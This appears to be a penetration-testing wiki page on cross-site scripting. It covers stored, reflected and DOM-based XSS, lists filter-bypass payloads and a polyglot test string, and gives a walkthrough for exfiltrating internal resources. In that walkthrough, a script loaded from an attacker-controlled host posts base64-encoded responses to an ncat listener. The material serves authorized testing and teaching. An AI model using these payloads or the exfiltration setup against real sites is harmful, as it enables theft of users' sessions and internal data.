---
authors: ShutdownRepo
category: web
---

# XSS (Cross-Site Scripting)

## Theory

Many web applications have input vectors that users can interact with. When those inputs are reflected in the content of a page and not sanitized or filtered enough, attackers can try to inject malicious code to alter that page. The most common attacks that exploit such vulnerabilities are XSS (Cross-Site Scripting) and defacement attacks. While this kind of defacement only alters the visual appearance of a website, an XSS can allow attackers to inject code/scripts (JavaScript for example) that will be executed by victims browsers, hence causing much more trouble to the users.

Executing arbitrary code on a victim's browser can allow an attacker to perform Cookie theft (when the cookies are not secured, attackers can steal them and use them to authenticate as the victims without having to know their password), Keylogging (attackers can spy on the victims and recover their keystrokes) or Phishing (attackers can change the site appearance and behavior and trick victims into sending sensitive information to the attackers servers).

There are three major types of XSS:

* Stored: the user input is stored on the website. It usually happens on user profiles, forums, chats and so on where the user content is permanently (or temporarily) stored. Attackers can inject malicious payloads and every user browsing the infected page will be affected. This is one of the most dangerous forms of XSS because exploitation requires no phishing and it can affect many users. XSS on pages that only the attacker's user has the right to browse (e.g. user settings page) are called self-XSS and are considered to have a close to 0 impact since it theoretically can't affect other users.
* Reflected: the user input is reflected but not stored. It usually happens on search forms, login pages and pages that reflect content for one response only. When the reflected vulnerable input is in the URI (`http://www.target.com/search.php?keyword=INJECTION`) attackers can craft a malicious URI and send it to the victims hoping they will browse it. This form of XSS usually requires phishing and attackers can be limited in the length of the malicious payload (cf. [this](https://serpstat.com/blog/how-long-should-be-the-page-url-length-for-seo/)).
* DOM-based: while stored and reflected XSS attacks exploit vulnerabilities in the server-side code, a DOM-based XSS exploits client-side ones (e.g. JavaScript used to help dynamically render a page). DOM-based XSS usually affect user inputs that are temporarily reflected, just like reflected XSS attacks.

## Practice

Testers need to identify input vectors (parts of the app that accept content from the users) that are stored or reflected.

* URI parameters for reflected and DOM-based XSS
* Other user inputs in forums, chats, comments, posts, and other stored content for stored XSS
* HTTP headers like Cookies (and even User-Agents in some cases)

One of the most famous payloads is `<script>alert('XSS');</script>` opening a pop-up window echoing "XSS". However, exploiting XSS is like playing "cat and mouse". Inputs can be filtered and filters can be bypassed. Here are some basic examples of XSS payloads.

```
<script>alert('XSS');</script>
<IMG SRC=JaVaScRiPt:alert('XSS')>
<IMG onmouseover="alert('XSS')">
<<SCRIPT>alert("XSS");//<</SCRIPT>
```

The following [website](https://transformations.jobertabma.nl/) ([GitHub project](https://github.com/jobertabma/transformations)) can help identify transformations applied to user inputs. This can help bypass filters and transformations to exploit XSS attacks.

The following payload is used for testing [SQL injections](sqli.md), XSS (Cross-Site Scripting) and [SSTI (Server-Side Template Injection)](ssti.md).

```
'"<svg/onload=prompt(5);>{{7*7}}
```

Tools like [XSStrike](https://github.com/s0md3v/XSStrike) (Python), [XSSer](https://github.com/epsylon/xsser) (Python), and [Dalfox](https://github.com/hahwul/dalfox) (Go) can also help in finding and exploiting XSS vulnerable input vectors by fuzzing them with unique payloads and then searching for unique patterns in the responses.

### Reading internal resources

An XSS is not limited to `alert()` or cookie theft. Because injected JavaScript runs in the context of the vulnerable page, it may be able to request resources that are reachable from the victim's browser but not from the tester's machine directly (for example, an internal web application, an administrative panel, or a service bound to `127.0.0.1`). If the browser is allowed to read the response, the script can send that data to a listener in a controlled test environment.

[myexfilxss](https://github.com/hack-ita/xss-internal-exfil-poc) is a minimal JavaScript PoC for demonstrating this behavior in authorized labs. It reads a response as raw bytes, encodes it in base64, and sends it in a single `POST` request with `Content-Type: text/plain`. This content type makes the outbound request a CORS-safelisted request, so it does not require a CORS preflight; it does not bypass the browser's other security controls.

First, obtain the PoC repository and enter the directory containing `myexfilxss.js`:

```bash
git clone --depth 1 https://github.com/hack-ita/xss-internal-exfil-poc.git "$HOME/xss-internal-exfil-poc"
cd "$HOME/xss-internal-exfil-poc"
```

Edit `myexfilxss.js` for your authorized lab: set `uri` to the internal URL being tested and replace the example address in `exfil.open(...)` with the address of your listener. Keep the script in this directory.

Run the listener and the HTTP server in **two separate terminals**. In the first terminal:

```bash
sudo ncat -klvnp 80
```

In the second terminal, start the server from the cloned repository directory (the directory that contains `myexfilxss.js`):

```bash
cd "$HOME/xss-internal-exfil-poc"
python3 -m http.server 8000
```

The script can then be loaded through the XSS in the authorized test page:

```html
<script src="http://YOUR_IP:8000/myexfilxss.js"></script>
```

Replace `YOUR_IP` with an address that the test browser can reach. The base64 data is the body of the `POST` request received by the listener; copy the request body (after the HTTP headers and blank line) and decode it:

```bash
printf '%s' 'BASE64_BODY' | base64 -d > response.bin
file response.bin
```

Use an output filename with the appropriate extension when the response format is known (for example, `.html`, `.json` or `.zip`).

> [!WARNING]
> The browser's same-origin policy, CORS, CSP and mixed-content protections still apply. The script executes with the origin of the page that includes it, even though the JavaScript file is hosted elsewhere. A request to a URL that is **same-origin** with that page can normally use the victim's existing browser session, including applicable cookies; the resource does not have to be unauthenticated. The server still enforces its normal authorization checks, so the response is available only to the extent that the victim's session is authorized.
>
> For a **cross-origin** URL, CORS determines whether JavaScript may read the response. The PoC as provided does not set `XMLHttpRequest.withCredentials`, so it does not send cross-origin cookies or other browser-managed credentials. A modified credentialed cross-origin request would require the target service to allow the page's specific origin and credentials (for example, with `Access-Control-Allow-Origin` set to that origin and `Access-Control-Allow-Credentials: true`); cookie `SameSite` rules and browser privacy settings may still prevent cookies from being sent.
>
> A Content Security Policy can also block loading the PoC through `script-src` or block its XHR requests through `connect-src`. Mixed-content protections may block HTTP resources or requests from an HTTPS page. Test these behaviors only in systems you own or are explicitly authorized to assess.

## Resources

[https://xss-game.appspot.com/](https://xss-game.appspot.com/)

[https://excess-xss.com/](https://excess-xss.com/)

[https://owasp.org/www-community/attacks/DOM_Based_XSS](https://owasp.org/www-community/attacks/DOM_Based_XSS)

[https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/XSS%20Injection)

[https://en.hackita.it/articoli/xss/](https://en.hackita.it/articoli/xss/)

[https://github.com/hack-ita/xss-internal-exfil-poc](https://github.com/hack-ita/xss-internal-exfil-poc)
